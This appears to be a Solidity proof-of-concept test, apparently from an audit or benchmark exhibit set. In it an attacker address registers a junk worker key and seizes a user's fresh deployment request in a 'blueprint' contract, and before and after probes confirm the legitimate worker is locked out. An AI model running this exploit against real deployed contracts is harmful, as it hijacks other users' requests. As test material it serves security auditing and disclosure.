// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0xBEEF);
    address constant USER = address(0xCAFE);
    address constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "server.url");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        // Probe before: legit worker claims a fresh Issued request successfully
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createRequest(pidA);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legit claim before attack should succeed");

        // Attacker registers a junk worker key and steals a fresh request
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createRequest(pidB);
        vm.startPrank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"01");
        blueprint.submitDeploymentRequest(pidB, reqB);
        vm.stopPrank();

        // Probe after: legit worker can no longer claim that fresh request
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}
